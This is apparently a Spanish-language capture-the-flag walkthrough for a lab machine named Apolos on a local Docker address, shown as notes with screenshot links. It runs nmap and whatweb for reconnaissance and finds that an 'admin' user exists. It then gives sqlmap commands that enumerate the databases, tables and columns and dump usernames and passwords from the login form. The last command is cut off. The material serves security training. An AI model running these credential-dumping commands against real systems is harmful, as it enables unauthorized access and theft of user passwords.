***
## Maquina Apolos

- Primera fase de reconocimiento con la herramienta nmap

```bash
 sudo bash /bin/nmapA.sh 172.17.0.2 
```

Se observa que tenemos el  puerto 80 abierto 

![[images/Pasted image 20241224191739.png]]
vemos que tecnologias corren en ese servidor con whatweb

```bash
whatweb http://172.17.0.2/
```
![[images/Pasted image 20241224204106.png]]
nos toca ver en el navegador que tenemos con el apache 
![[images/Pasted image 20241224191940.png]]

el la pagina se nos muestra un apartado de login 
![[images/Pasted image 20241224192333.png]]

no registramos para ver un posible para entrar 

![[images/Pasted image 20241224192624.png]]

aprovamos con admin y si existe el usuario admin
![[images/Pasted image 20241224192908.png]]

Vemos la respuesta del servidor 
![[images/Pasted image 20241224194932.png]]


vemos que usuario existe admin


lanzamos un sqlmap

```bash
sudo sqlmap -u 'http://172.17.0.2/login.php' --dbs --batch --forms
```
para un waf

```bash
sudo sqlmap -u 'http://172.17.0.2/login.php' --cookie="PHPSESSID=r2hir82mh8a...lbdcm3j6qp" --dbs --batch

```

ver las tablas 

```bash
sqlmap -u 'http://172.17.0.2/login.php' -D users --tables --batch --forms
```

para ver las colummnas 

```bash
sqlmap -u 'http://172.17.0.2/login.php' -D users -T usuarios --columns --batch --forms
```


```bash
p -u 'http://172.17.0.2/login.php' -D users -T usuarios -C username,password --dump --batch --forms
```



